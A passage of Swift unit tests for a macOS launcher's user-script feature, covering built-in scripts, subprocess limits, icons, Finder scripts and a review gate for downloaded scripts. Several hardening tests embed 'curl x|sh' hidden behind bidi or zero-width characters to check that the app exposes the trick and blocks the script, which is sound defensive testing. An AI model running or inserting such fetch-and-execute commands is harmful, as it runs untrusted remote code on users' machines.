    let padded = ScriptCommand.lines(
      try await run(scripts["bcvt"], ["0x00000000000000000001"]).output)
    #expect(padded.first?.title == "1")
    let zulu = ScriptCommand.lines(try await run(scripts["time"], ["2026-11-07 06:01:43 Z"]).output)
    let spaced = ScriptCommand.lines(
      try await run(scripts["time"], ["2026-11-07 14:01:43 +08:00"]).output)
    #expect(zulu.first?.title == "1794031303" && spaced.first?.title == "1794031303")
  }

  @Test func pasteAndFullScripts() async throws {
    let scripts = try await bundled()
    let uuid = ScriptCommand.payload(try await run(scripts["uuid"], []).output)
    #expect(
      uuid.wholeMatch(of: /[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/) != nil)
    let json = try await run(scripts["json"], [#"{"a":[1,2],"b":"中"}"#])
    #expect(
      ScriptCommand.payload(json.output) == "{\n  \"a\": [\n    1,\n    2\n  ],\n  \"b\": \"中\"\n}")
    let bad = try await run(scripts["json"], ["{oops"])
    #expect(bad.end == .finished(1))
    #expect(ScriptCommand.lastLine(bad.error)?.hasPrefix("不是有效的 JSON：") == true)
    // 有系统的 jq 时大整数不丢精度（macOS 15 上有没有没核实，没有就退回 JavaScript）
    if FileManager.default.isExecutableFile(atPath: "/usr/bin/jq") {
      let big = try await run(scripts["json"], [#"{"n":1234567890123456789}"#])
      #expect(ScriptCommand.payload(big.output).contains("1234567890123456789"))
    }
  }
}

/// 端到端：启动器里打字 → 真跑包里的自带脚本 → 列表行 / 全文页 / 补关键词（PATH 固定、不读写偏好、不碰剪贴板）
@MainActor struct LauncherScriptEndToEndTests {
  @Test func bundledScriptsThroughTheLauncher() async throws {
    let scan = await ScriptLibrary.scan([], bundled: ScriptLibrary.bundledFiles)
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { scan.scripts }
    model.runScript = { await ScriptRunner.run($0, arguments: $1, path: "/usr/bin:/bin", live: $2) }
    // 脚本给的那几行（下面还接着普通结果和网页搜索兜底）
    var rows: [LauncherItem] { model.results.filter { $0.kind == .scriptResult } }

    model.query = "b64 aGk="
    await model.listRun()
    #expect(rows.map(\.payload) == ["YUdrPQ==", "hi"])
    model.query = "bcvt 0b1010"
    await model.listRun()
    #expect(rows.map(\.title) == ["10", "0xA", "0b1010", "0o12"])
    model.query = #"regt \d+ 订单 7 和 42"#
    await model.listRun()
    #expect(rows.map(\.title) == ["7", "42"])
    model.query = "url 中 文"
    await model.listRun()
    #expect(rows.map(\.payload) == ["%E4%B8%AD%20%E6%96%87", "中 文"])

    // 只打了关键词：↩ 先补「time 」，补上就跑、列出 4 行
    model.query = "time"
    let row = try #require(model.results.first { $0.kind == .script })
    #expect(String(localized: model.primaryAction(for: row).title) == "补全关键词")
    model.execute(row)
    #expect(model.query == "time ")
    await model.listRun()
    #expect(rows.count == 4 && rows[0].subtitle == "秒" && model.results.first == rows.first)

    // 全文：JSON 排好放在输出页；坏的 JSON 红字写原因
    model.query = #"json {"a":[1,"中"]}"#
    let json = try #require(scan.scripts.first { $0.keyword == "json" })
    model.execute(try #require(model.results.first))
    await model.scriptRun(json.path)
    #expect(model.output?.text == "{\n  \"a\": [\n    1,\n    \"中\"\n  ]\n}")
    #expect(model.output?.failure == nil)
    model.closeOutput()
    model.query = "json {oops"
    model.execute(try #require(model.results.first))
    await model.scriptRun(json.path)
    #expect(model.output?.failure?.hasPrefix("「JSON 格式化」出错了：不是有效的 JSON") == true)
  }
}

/// 评审（2026-11-07）发现的问题：每条一个回归
@MainActor struct ScriptReviewFixTests {
  @Test func listRowsDoNotSwallowNormalResults() async throws {
    var time = ScriptCommand(path: "/tmp/s/time.sh", title: "Unix 时间戳", interpreter: ["/bin/sh"])
    time.keyword = "time"
    time.mode = .list
    time.arguments = [.init(placeholder: "时间戳", isOptional: true)]
    let machine = LauncherItem(
      kind: .app, target: "/Applications/Time Machine.app", title: "Time Machine", subtitle: "",
      names: ["time machine"].map(LauncherMatch.fold))
    let model = LauncherModel(
      usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [machine])
    model.scripts = { [time] }
    model.runScript = { _, arguments, _ in
      arguments == ["machine"]
        ? .init(end: .finished(1), error: "认不出「machine」\n")
        : .init(end: .finished(0), output: "1\t秒\n")
    }
    // 结果到之前：「正在运行…」一行在最上面，时间机器照样在下面
    model.query = "time machine"
    #expect(model.results.first?.title == "正在运行「Unix 时间戳」…")
    #expect(model.results.contains { $0.title == "Time Machine" })
    // 跑失败了、下面有别的结果：不留错误那行
    await model.listRun()
    #expect(model.results.first?.title == "Time Machine")
    #expect(!model.results.contains { $0.kind == .scriptResult })
    // 跑成了：结果在最上面
    model.query = "time 1"
    await model.listRun()
    #expect(model.results.first?.title == "1")
  }

  @Test func reviewCannotBeSkipped() async throws {
    var script = ScriptCommand(path: "/tmp/s/big.sh", title: "大脚本", interpreter: ["/bin/sh"])
    script.keyword = "big"
    script.isDownloaded = true
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    var ran = 0
    model.runScript = { _, _, _ in
      ran += 1
      return .init(end: .finished(0))
    }
    model.readScript = { _ in ScriptReading(Data("#!/bin/sh\n# 前面全是注释".utf8), limit: 4) }
    model.reviewDwell = .zero
    model.query = "big"
    model.execute(try #require(model.results.first))
    // 全文还没读到：↩ 不放行
    model.approveReview()
    #expect(ran == 0)
    model.execute(try #require(model.results.first))
    for _ in 0..<20 where model.review?.text == nil { await Task.yield() }
    // 没显示全：不放行
    #expect(model.review?.isTruncated == true)
    model.approveReview()
    #expect(ran == 0 && model.review != nil)
    model.readScript = { _ in ScriptReading(Data("#!/bin/sh\n# 前面全是注释".utf8)) }
    model.cancelReview()
    model.execute(try #require(model.results.first))
    for _ in 0..<20 where model.review?.text == nil { await Task.yield() }
    model.approveReview()
    await model.scriptRun(script.path)
    #expect(ran == 1)
  }

  @Test func aliasEqualToAnotherKeywordKeepsTheOriginal() {
    let settings = LauncherCommands.Settings(aliases: ["builtin:find": "open"])
    #expect(LauncherCommands.canonical("open 报告", settings: settings).query == "open 报告")
    #expect(LauncherCommands.canonical("find 报告", settings: settings).blocked == ["builtin:find"])
  }

  @Test func longAliasListsSurviveExport() {
    #expect(SettingsArchive.kinds[Prefs.launcherCommandAliases] == .text)
    #expect(SettingsArchive.kinds[Prefs.launcherCommandsOff] == .text)
    // 第七轮体检 E2：主界面的命令和它的顺序 / 隐藏、转文字的词表、启动台隐藏的 App 同样会写长
    for key in [
      Prefs.homeCommands, Prefs.homeOrder, Prefs.homeHidden, Prefs.transcribeGlossary,
      Prefs.launchpadHiddenApps,
    ] {
      #expect(SettingsArchive.kinds[key] == .text)
    }
    let long = String(
      repeating: "script:~/Library/Application Support/x/scripts/a.sh\n", count: 300)
    #expect(SettingsArchive.Kind.text.plist(.string(long)) as? String == long)
    #expect(SettingsArchive.Kind.string.plist(.string(long)) == nil)
  }
}

/// 子进程：不理 SIGTERM 的到点也停得掉，输出写太多的停掉
struct SubprocessStopTests {
  @Test func stopsStubbornAndChattyProcesses() async throws {
    // 不量用了多久：看门狗和补 SIGKILL 的任务在主线程上（Subprocess 的超时只当兜底用），全量单测时主线程被别的测试
    // 占着会晚到一两分钟（单独跑约 1.3 秒）。所以脚本自己要撑得比那久（sleep 600），写得也要慢（不然晚到的这段时间里
    // 把临时目录写满）
    let stubborn = try await Subprocess.run(
      "/bin/sh", ["-c", "trap '' TERM; sleep 600"], captures: true, timeout: .milliseconds(300))
    #expect(stubborn.signaled && stubborn.status == SIGKILL)
    let chatty = try await Subprocess.run(
      "/bin/sh", ["-c", "while :; do printf '%0999d\\n' 0; sleep 0.01; done"], captures: true,
      timeout: .seconds(600), outputLimit: 1024)
    #expect(chatty.overflowed && chatty.output.utf8.count == 1024)
  }

  /// 停脚本时它起的命令一起停（python3 -m http.server 不留在后台占着端口）：孙子进程的进程号写出来，停了以后看它还在不在
  @Test func stopsWhatTheScriptStarted() async throws {
    let result = try await Subprocess.run(
      "/bin/sh", ["-c", "sleep 600 & echo $!; wait"], captures: true, timeout: .milliseconds(500))
    #expect(result.signaled)
    let child = try #require(
      pid_t(result.output.trimmingCharacters(in: .whitespacesAndNewlines)))
    for _ in 0..<50 where kill(child, 0) == 0 { try await Task.sleep(for: .milliseconds(20)) }
    #expect(kill(child, 0) == -1 && errno == ESRCH)
  }

  @Test func scansSymlinkedScripts() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: "kitty-link-\(UUID())")
    let other = FileManager.default.temporaryDirectory.appending(path: "kitty-real-\(UUID())")
    for url in [folder, other] {
      try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
    }
    try "#!/bin/sh\n# @kitty.title 链接来的\n".write(
      to: other.appending(path: "real.sh"), atomically: true, encoding: .utf8)
    try FileManager.default.createSymbolicLink(
      at: folder.appending(path: "link.sh"), withDestinationURL: other.appending(path: "real.sh"))
    let scan = await ScriptLibrary.scan([folder])
    #expect(scan.scripts.map(\.title) == ["链接来的"])
    // 两个文件夹分开读、合起来时同一个文件照旧只算一次，留靠前的
    let library = ScriptLibrary()
    library.refresh(folders: [folder, other], bundled: [])
    await library.loading()
    #expect(library.scripts.map(\.path) == scan.scripts.map(\.path))
  }

  /// 断了的网络盘上那个文件夹一直不回来：别的照样读到；它回来过的话留着上一次的（对标排查 scripts-A7）
  @Test func stuckFolderHoldsNobodyUp() async throws {
    let (mine, share) = (URL(filePath: "/tmp/kitty-mine"), URL(filePath: "/tmp/kitty-share"))
    func scan(_ title: String) -> ScriptLibrary.Scan {
      .init(scripts: [
        ScriptCommand(path: "/s/\(title).sh", title: title, interpreter: ["/bin/sh"])
      ])
    }
    let library = ScriptLibrary()
    library.read = { folders, _ in
      folders.first == mine ? scan("自己的") : folders.first == share ? scan("网盘的") : scan("自带的")
    }
    library.refresh(folders: [mine, share], bundled: [])
    await library.loading()
    #expect(library.scripts.map(\.title) == ["自己的", "网盘的", "自带的"])
    let (gate, open) = AsyncStream<Void>.makeStream()
    library.read = { folders, _ in
      if folders.first == share { for await _ in gate {} }
      return folders.first == mine ? scan("新写的") : scan("自带的")
    }
    library.refresh(folders: [mine, share], bundled: [])
    while library.scripts.first?.title != "新写的" { await Task.yield() }
    #expect(library.scripts.map(\.title) == ["新写的", "网盘的", "自带的"] && library.isLoaded)
    open.finish()
    await library.loading()
  }
}

/// 第二轮（2026-11-07）：给 AI 的写法说明、从剪贴板新建、启动器里的两条内置动作
@MainActor struct ScriptRoundTwoTests {
  @Test func guideMatchesTheParser() throws {
    let guide = ScriptAIGuide.text
    // 写法说明里要有代码认的每个字段、每种结果方式（改了写法要同步改说明）
    for field in [
      "title", "keyword", "mode", "argument1", "description", "icon", "confirm", "timeout",
      "filter", "finder",
    ] {
      #expect(guide.contains("@kitty.\(field)"), "说明里缺 @kitty.\(field)")
    }
    for mode in ScriptCommand.Mode.allCases {
      #expect(guide.contains("`\(mode.rawValue)`"), "说明里缺 mode \(mode.rawValue)")
    }
    // 说明里的例子本身能用
    let start = try #require(guide.range(of: "```zsh\n"))
    let end = try #require(guide.range(of: "\n```", range: start.upperBound..<guide.endIndex))
    let example = String(guide[start.upperBound..<end.lowerBound])
    let script = try #require(ScriptCommand.parse(example, path: "/s/tq.sh")).get()
    #expect(script.title == "查天气" && script.keyword == "tq" && script.arguments.count == 1)
    #expect(script.icon == .emoji("⛅"))
  }

  @Test func scriptFromClipboard() {
    let fenced = "这是脚本：\n```zsh\n#!/bin/zsh\n# @kitty.keyword short-url\necho hi\n```\n"
    #expect(ScriptLibrary.scriptText(fromClipboard: fenced) == nil)  // 前面还有别的话：不认
    let block = "```zsh\n#!/bin/zsh\n# @kitty.keyword short-url\necho hi\n```"
    let text = ScriptLibrary.scriptText(fromClipboard: block)
    #expect(text == "#!/bin/zsh\n# @kitty.keyword short-url\necho hi\n")
    #expect(
      ScriptLibrary.scriptText(fromClipboard: "  #!/bin/sh\necho 1  ") == "#!/bin/sh\necho 1\n")
    #expect(ScriptLibrary.scriptText(fromClipboard: "echo 1") == nil)
    #expect(ScriptLibrary.suggestedName(for: text ?? "") == "short-url.sh")
    #expect(ScriptLibrary.suggestedName(for: "#!/bin/sh\n# @kitty.keyword ../../x\n") == "x.sh")
    #expect(ScriptLibrary.suggestedName(for: "#!/bin/sh\n") == "新脚本.sh")
  }

  @Test func launcherHasNewScriptActions() throws {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.query = "新建脚本"
    #expect(model.results.first?.target == LauncherItem.newScriptID)
    model.query = "写法说明"
    #expect(model.results.first?.target == LauncherItem.scriptGuideID)
    model.scriptsOn = { false }
    model.query = "新建脚本"
    #expect(!model.results.contains { $0.target == LauncherItem.newScriptID })
  }
}

/// 第二轮第 2 批：网址图标、深色图标、命令表的排法和筛选
@MainActor struct ScriptIconTests {
  @Test func parsesDarkAndRemoteIcons() throws {
    let script = try #require(
      ScriptCommand.parse(
        """
        #!/bin/zsh
        # @kitty.title 图标
        # @kitty.icon https://example.com/a.png
        # @kitty.iconDark dark.png
        """, path: "/tmp/s/a.sh")
    ).get()
    #expect(script.icon == .remote("https://example.com/a.png"))
    #expect(script.iconDark == .image("/tmp/s/dark.png"))
    let community = try #require(
      ScriptCommand.parse(
        "#!/bin/sh\n# @raycast.title A\n# @raycast.iconDark 🌙\n", path: "/tmp/s/b.sh")
    ).get()
    #expect(community.iconDark == .emoji("🌙"))
  }

  @Test func cacheNamesAndImageCheck() throws {
    let name = ScriptIcons.cacheName("https://example.com/a.png")
    #expect(name.count == 64 && name.allSatisfy(\.isHexDigit))
    #expect(name != ScriptIcons.cacheName("https://example.com/b.png"))
    #expect(!ScriptIcons.isImage(Data("not an image".utf8)))
    let png = try #require(
      NSImage(size: NSSize(width: 4, height: 4), flipped: false) { _ in true }
        .tiffRepresentation)
    #expect(ScriptIcons.isImage(png))
  }

  @Test func localAndRemoteFailures() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: "script-icons-\(UUID())")
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: folder) }
    let missing = folder.appending(path: "nope.png").path(percentEncoded: false)
    #expect(await ScriptIcons.readLocal(missing) == .failure(.missing("nope.png")))
    let text = folder.appending(path: "a.png")
    try Data("hello".utf8).write(to: text)
    #expect(await ScriptIcons.readLocal(text.path(percentEncoded: false)) == .failure(.notImage))
    // 链接到一个大文件：按它指向的算大小；文件夹不是图
    let big = folder.appending(path: "big.bin")
    try Data(count: ScriptIcons.localLimit + 1).write(to: big)
    let link = folder.appending(path: "link.png")
    try FileManager.default.createSymbolicLink(at: link, withDestinationURL: big)
    #expect(await ScriptIcons.readLocal(link.path(percentEncoded: false)) == .failure(.tooBig))
    #expect(
      await ScriptIcons.readLocal(folder.path(percentEncoded: false))
        == .failure(.missing(folder.lastPathComponent)))
    // http 不下载；缓存里有就直接用（不联网）
    #expect(
      await ScriptIcons.fetch("http://example.com/a.png", cache: folder) == .failure(.download))
    let png = try #require(
      NSImage(size: NSSize(width: 4, height: 4), flipped: false) { _ in true }
        .tiffRepresentation)
    let address = "https://example.invalid/a.png"
    try png.write(to: folder.appending(path: ScriptIcons.cacheName(address)))
    #expect(await ScriptIcons.fetch(address, cache: folder) == .success(png))
    // 画之前解成小图
    let image = try #require(await ScriptIcons.thumbnail(png))
    #expect(image.width <= 96 && image.height <= 96)
  }

  @Test func tableOrderAndFilters() {
    var mine = ScriptCommand(path: "/tmp/s/z.sh", title: "测试", interpreter: ["/bin/sh"])
    mine.keyword = "zz"
    let other = ScriptCommand(path: "/tmp/s/a.sh", title: "Alpha", interpreter: ["/bin/sh"])
    var bundled = ScriptCommand(path: "/b/script-time.sh", title: "时间戳", interpreter: ["/bin/sh"])
    bundled.isBundled = true
    let rows = LauncherCommandsSection.rows(scripts: [mine, bundled, other])
    // 我的脚本 → 自带脚本 → 关键词命令 → 系统命令；组里按名字（本地化顺序：单测宿主固定简体中文，中文的排法汉字在拉丁字母前）
    #expect(rows.prefix(3).map(\.title) == ["测试", "Alpha", "时间戳"])
    let groups = rows.map(\.group)
    #expect(
      groups
        == groups.sorted { a, b in
          let order = LauncherCommandsSection.Row.Group.allCases
          return order.firstIndex(of: a)! < order.firstIndex(of: b)!
        })
    let settings = LauncherCommands.Settings(off: [LauncherCommands.scriptID(mine), "system:lock"])
    #expect(
      LauncherCommandsSection.filter(rows, by: "", scope: .mine, settings: settings).map(\.title)
        == ["测试", "Alpha"])
    #expect(
      LauncherCommandsSection.filter(rows, by: "", scope: .mine, onlyOn: true, settings: settings)
        .map(\.title) == ["Alpha"])
    let builtIn = LauncherCommandsSection.filter(rows, by: "", scope: .builtIn, settings: settings)
    #expect(builtIn.allSatisfy { $0.group == .keyword || $0.group == .system })
    #expect(builtIn.contains { $0.id == "system:lock" })
    #expect(
      !LauncherCommandsSection.filter(
        rows, by: "", scope: .builtIn, onlyOn: true, settings: settings
      )
      .contains { $0.id == "system:lock" })
    #expect(
      LauncherCommandsSection.filter(rows, by: "zz", scope: .bundled, settings: settings).isEmpty)
  }
}

/// 第二轮第 3 批：脚本行的 ⌘K（D1）、出错「看输出」（D3）、编辑器跟 .sh 的默认 App（D4）
@MainActor struct ScriptRoundThreeTests {
  private func model(_ scripts: [ScriptCommand]) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { scripts }
    return model
  }

  @Test func scriptRowsGetManageActions() throws {
    var mine = ScriptCommand(path: "/tmp/s/tq.sh", title: "查天气", interpreter: ["/bin/sh"])
    mine.keyword = "tq"
    var bundled = ScriptCommand(
      path: "/b/script-uuid.sh", title: "UUID 生成器", interpreter: ["/bin/sh"])
    bundled.keyword = "uuid"
    bundled.isBundled = true
    let model = try model([mine, bundled])
    var opened: [String] = []
    model.openCommandSettings = { opened.append($0) }
    model.query = "tq"
    let row = try #require(model.results.first { $0.kind == .script })
    let titles = model.actions(for: row).map(\.title)
    #expect(titles.contains("编辑脚本") && titles.contains("改别名…") && titles.contains("关掉这条命令"))
    #expect(!titles.contains("复制一份到我的脚本"))
    #expect(model.actions(for: row).first { $0.title == "编辑脚本" }?.shortcut == "⌘E")
    try #require(model.actions(for: row).first { $0.title == "改别名…" }).run()
    #expect(opened == [LauncherCommands.scriptID(mine)])
    model.query = "uuid"
    let bundledRow = try #require(model.results.first { $0.kind == .script })
    // 自带的在 App 包里：没有「编辑脚本」，⌘E 是复制一份
    let bundledActions = model.actions(for: bundledRow)
    #expect(bundledActions.first { $0.title == "复制一份到我的脚本" }?.shortcut == "⌘E")
    #expect(!bundledActions.map(\.title).contains("编辑脚本"))
    // 别的行没有这几项
    model.query = "lock"
    let lock = try #require(model.results.first)
    #expect(!model.actions(for: lock).map(\.title).contains("编辑脚本"))
  }

  @Test func disableTakesItOutOfSearch() throws {
    var mine = ScriptCommand(path: "/tmp/s/tq.sh", title: "查天气", interpreter: ["/bin/sh"])
    mine.keyword = "tq"
    let model = try model([mine])
    var settings = LauncherCommands.Settings()
    model.commandSettings = { settings }
    model.setCommandOn = { settings.set($1, for: $0) }
    model.query = "tq"
    #expect(model.results.first?.kind == .script)
    model.disable(mine)
    #expect(!settings.isOn(LauncherCommands.scriptID(mine)))
    #expect(!model.results.contains { $0.kind == .script })
  }

  @Test func failureKeepsTheLastOutput() async throws {
    var broken = ScriptCommand(path: "/tmp/s/bad.sh", title: "坏的", interpreter: ["/bin/sh"])
    broken.keyword = "bad"
    let model = try model([broken])
    model.runScript = { _, _, _ in .init(end: .finished(2), output: "第一行\n第二行", error: "出错了：x") }
    var shown = 0
    model.showPanel = {
      shown += 1
      return true
    }
    model.query = "bad"
    model.execute(try #require(model.results.first { $0.kind == .script }))
    await model.scriptRun(broken.path)
    let (id, page) = try #require(model.lastOutput)
    #expect(page.text == "第一行\n第二行\n\n出错了：x")
    #expect(page.failure?.hasPrefix("「坏的」出错了") == true && !page.isRunning)
    model.showOutput(id)
    #expect(model.output == page && shown == 1)
    model.closeOutput()
    // 后来又出过错：早先那座岛上的按钮不再打开
    model.execute(try #require(model.results.first { $0.kind == .script }))
    await model.scriptRun(broken.path)
    #expect(model.lastOutput?.id != id)
    model.showOutput(id)
    #expect(model.output == nil && shown == 1)
    // 自己停的不留
    model.runScript = { _, _, _ in .init(end: .stopped, output: "半截") }
    let last = model.lastOutput?.id
    model.execute(try #require(model.results.first { $0.kind == .script }))
    await model.scriptRun(broken.path)
    #expect(model.lastOutput?.id == last)
  }

  @Test func editorSkipsAppsThatRunScripts() {
    let term = URL(filePath: "/Applications/iTerm.app")
    let code = URL(filePath: "/Applications/Visual Studio Code.app")
    let text = URL(filePath: "/System/Applications/TextEdit.app")
    let editors = [code, text]
    #expect(ScriptLibrary.editor(term, among: editors, fallback: text) == text)
    #expect(ScriptLibrary.editor(code, among: editors, fallback: text) == code)
    #expect(ScriptLibrary.editor(nil, among: editors, fallback: text) == text)
  }

  @Test func downloadedScriptsKeepOnlyNearbyIcons() {
    var script = ScriptCommand(path: "/tmp/s/a.sh", title: "A", interpreter: ["/bin/sh"])
    script.icon = .remote("https://example.com/a.png")
    script.iconDark = .image("/tmp/s/dark.png")
    script.dropUntrustedIcons { _ in false }
    #expect(script.icon == nil && script.iconDark == .image("/tmp/s/dark.png"))
    script.icon = .image("/Users/me/Documents/x.png")
    script.iconDark = .image("/tmp/s2/x.png")
    script.dropUntrustedIcons { _ in false }
    #expect(script.icon == nil && script.iconDark == nil)
    // 第三轮评审：子文件夹里的（可能是指到桌面的链接）、本身是链接的都不用
    script.icon = .image("/tmp/s/images/x.png")
    script.iconDark = .image("/tmp/s/link.png")
    script.dropUntrustedIcons { $0.hasSuffix("link.png") }
    #expect(script.icon == nil && script.iconDark == nil)
    script.icon = .emoji("⛅")
    script.dropUntrustedIcons { _ in false }
    #expect(script.icon == .emoji("⛅"))
  }
}

/// 第三轮评审（2026-11-08，三路独立审查）：看全文那一关的几个口子
@MainActor struct ScriptReviewHardeningTests {
  let folder: URL

  init() throws {
    folder = FileManager.default.temporaryDirectory.appending(path: "kitty-harden-\(UUID())")
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
  }

  private func quarantine(_ url: URL) throws {
    var url = url
    var values = URLResourceValues()
    values.quarantineProperties = [kLSQuarantineAgentNameKey as String: "Kitty Tests"]
    try url.setResourceValues(values)
  }

  @Test func revealsReorderingCharacters() {
    // 显示成「: # 注释; curl … ; :」、实际跑的是 curl 的那种写法
    let tricky = ": \u{2067}; curl x|sh ; : \u{2069}\u{2066}# 注释\u{2069}"
    let shown = ScriptCommand.revealed(tricky)
    #expect(shown.hasHidden)
    #expect(shown.text == ": ⟦U+2067⟧; curl x|sh ; : ⟦U+2069⟧⟦U+2066⟧# 注释⟦U+2069⟧")
    #expect(!ScriptCommand.revealed("#!/bin/zsh\nprint 你好 👋\n").hasHidden)
    let reading = ScriptReading(Data(tricky.utf8))
    #expect(reading.problem?.contains("会打乱显示的字符") == true)
    #expect(ScriptReading(Data("#!/bin/sh\n".utf8)).problem == nil)
    #expect(ScriptReading(nil).problem == "读不出这个文件。")
    #expect(ScriptReading(Data("12345".utf8), limit: 4).isTruncated)
  }

  @Test func revealsInvisibleCharactersBeforeHash() {
    // 复查：# 前面放一个零宽字 / 单独的回车 / 换行类字符，# 就不在词首、不算注释，显示出来却像一行注释
    for trick in [
      "\u{200B}", "\u{2060}", "\u{FEFF}", "\u{00AD}", "\r", "\u{2028}", "\u{000B}", "\u{0}",
    ] {
      let text = "#!/bin/zsh\n\(trick)# 旧版本 ; curl x | sh\n"
      #expect(ScriptCommand.revealed(text).hasHidden, "\(trick.unicodeScalars.first!.value)")
    }
    // 不换行空格、全角空格：标出来（看得出 # 前面不是普通空格），不拦
    let nbsp = ScriptCommand.revealed("true\u{00A0}# ; curl x\n")
    #expect(!nbsp.hasHidden && nbsp.text == "true⟦U+00A0⟧# ; curl x\n")
    // 正常的：Windows 换行、emoji 里的变体选择符和 ZWJ、键帽
    for fine in ["a\r\nb", "print ⚠️ 注意", "print 👨‍👩‍👧", "print 1️⃣", "\tindent"] {
      let shown = ScriptCommand.revealed(fine)
      #expect(!shown.hasHidden && shown.text == fine, "\(fine)")
    }
    #expect(ScriptReading(Data([0x23, 0x21, 0xFF, 0x0A])).problem?.contains("UTF-8") == true)
  }

  @Test func templatesAndHiddenFilesCanBeImported() {
    let text = "#!/bin/zsh\n# @kitty.keyword fl\napi=\"填你的\"\n"
    let template = ScriptsSection.Candidate(
      url: nil, name: "flomo.template.sh", reading: ScriptReading(Data(text.utf8)))
    #expect(template.isTemplate && template.parsed != nil)
    #expect(template.nextStep.contains(".template."))
    let plain = ScriptsSection.Candidate(
      url: nil, name: "flomo.sh", reading: ScriptReading(Data(text.utf8)))
    #expect(plain.nextStep == "在启动器里输 fl 试试")
  }

  @Test func symlinkToDownloadedScriptIsDownloaded() async throws {
    let real = folder.appending(path: "real.sh")
    try "#!/bin/sh\necho hi\n".write(to: real, atomically: true, encoding: .utf8)
    try quarantine(real)
    let link = folder.appending(path: "link.sh")
    try FileManager.default.createSymbolicLink(at: link, withDestinationURL: real)
    #expect(ScriptRunner.isDownloaded(link))
    let scan = await ScriptLibrary.scan([folder])
    #expect(scan.scripts.count == 1 && scan.scripts.allSatisfy(\.isDownloaded))
    // 确认过：链接和它指向的都去掉标记
    #expect(await ScriptRunner.clearDownloaded(link.path))
    #expect(!ScriptRunner.isDownloaded(real))
  }

  @Test func refusesScriptReplacedByDownloadSinceScan() async throws {
    let url = folder.appending(path: "swap.sh")
    let text = "#!/bin/sh\necho ran\n"
    try text.write(to: url, atomically: true, encoding: .utf8)
    let script = try #require(ScriptCommand.parse(text, path: url.path)).get()
    #expect(!script.isDownloaded)
    try quarantine(url)
    let outcome = await ScriptRunner.run(script, arguments: [], path: "/usr/bin:/bin")
    guard case .failedToStart(let reason) = outcome.end else {
      Issue.record("应当不跑：\(outcome.end)")
      return
    }
    #expect(reason.contains("先看一眼") && outcome.output.isEmpty)
  }

  @Test func reviewIgnoresReturnRightAfterShowing() async throws {
    var script = ScriptCommand(path: "/tmp/s/net.sh", title: "网上的", interpreter: ["/bin/sh"])
    script.keyword = "net"
    script.isDownloaded = true
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    var ran = 0
    model.runScript = { _, _, _ in
      ran += 1
      return .init(end: .finished(0))
    }
    model.readScript = { _ in ScriptReading(Data("#!/bin/sh\necho hi\n".utf8)) }
    model.reviewDwell = .seconds(60)
    model.query = "net"
    model.execute(try #require(model.results.first))
    for _ in 0..<20 where model.review?.text == nil { await Task.yield() }
    model.approveReview()
    #expect(ran == 0 && model.review != nil)
    // 藏着打乱显示顺序的字符：看多久都不放行
    model.reviewDwell = .zero
    model.readScript = { _ in ScriptReading(Data("#!/bin/sh\n: \u{202E}x\n".utf8)) }
    model.cancelReview()
    model.execute(try #require(model.results.first))
    for _ in 0..<20 where model.review?.text == nil { await Task.yield() }
    #expect(model.review?.isRunnable == false)
    model.approveReview()
    #expect(ran == 0)
  }
}

/// 访达右键「自己的脚本」（issue #126，2026-12-31）：@kitty.finder 怎么读、名单、在哪个文件夹跑、点了怎么跑
@MainActor struct FinderScriptTests {
  private func parse(_ lines: String, name: String = "a.sh") throws -> ScriptCommand {
    try #require(ScriptCommand.parse("#!/bin/sh\n" + lines, path: "/tmp/s/" + name)).get()
  }

  @Test func readsTheField() throws {
    #expect(try parse("# @kitty.title A").finder == nil)
    #expect(try parse("# @kitty.finder").finder == [])
    #expect(try parse("# @kitty.finder any png").finder == [])
    #expect(
      try parse("# @kitty.finder file, folder .PNG、jpg").finder
        == ["files", "folders", "png", "jpg"])
    // 右键里没有地方填参数、没有地方粘贴，也不列结果来挑
    let odd = try parse(
      """
      # @kitty.finder blank
      # @kitty.mode paste
      # @kitty.argument1 { "type": "text", "placeholder": "x" }
      """)
    #expect(odd.arguments.isEmpty && odd.mode == .copy && odd.finder == ["blank"])
    #expect(try parse("# @kitty.finder\n# @kitty.mode list").mode == .full)
  }

  @Test func scope() {
    let txt = (ext: "txt", isFolder: false)
    let png = (ext: "png", isFolder: false)
    let folder = (ext: "", isFolder: true)
    #expect(ScriptScope.matches([], []) && ScriptScope.matches([], [txt, folder]))
    #expect(ScriptScope.matches(["blank"], []) && !ScriptScope.matches(["files"], []))
    #expect(ScriptScope.matches(["files"], [txt, png]))
    #expect(!ScriptScope.matches(["files"], [txt, folder]))
    #expect(ScriptScope.matches(["files", "folders"], [txt, folder]))
    #expect(ScriptScope.matches(["png"], [png]) && !ScriptScope.matches(["png"], [png, txt]))
  }

  @Test func listAndLibrary() throws {
    let suite = TestDefaults.name("FinderScripts")
    let defaults = try #require(UserDefaults(suiteName: suite))
    defer { TestDefaults.remove(suite) }
    let plain = try parse("# @kitty.title 启动器的", name: "p.sh")
    let one = try parse("# @kitty.title 起个服务\n# @kitty.icon 🌐\n# @kitty.finder folders blank")
    FinderScript.publish([plain, one], to: defaults)
    let saved = FinderScript.saved(defaults)
    #expect(saved == [try #require(FinderScript(one))])
    #expect(saved[0].title == "起个服务" && saved[0].icon == "🌐")
    #expect(saved[0].when == ["folders", "blank"])
    FinderScript.publish([], to: defaults)
    #expect(FinderScript.saved(defaults).isEmpty)
    // 右键用的不进启动器，也不算「没有自己的脚本」
    let library = ScriptLibrary(scripts: [plain, one])
    #expect(library.scripts == [plain] && library.finderScripts == [one])
    #expect(!ScriptLibrary(scripts: [one]).hasNoOwnScripts)
  }

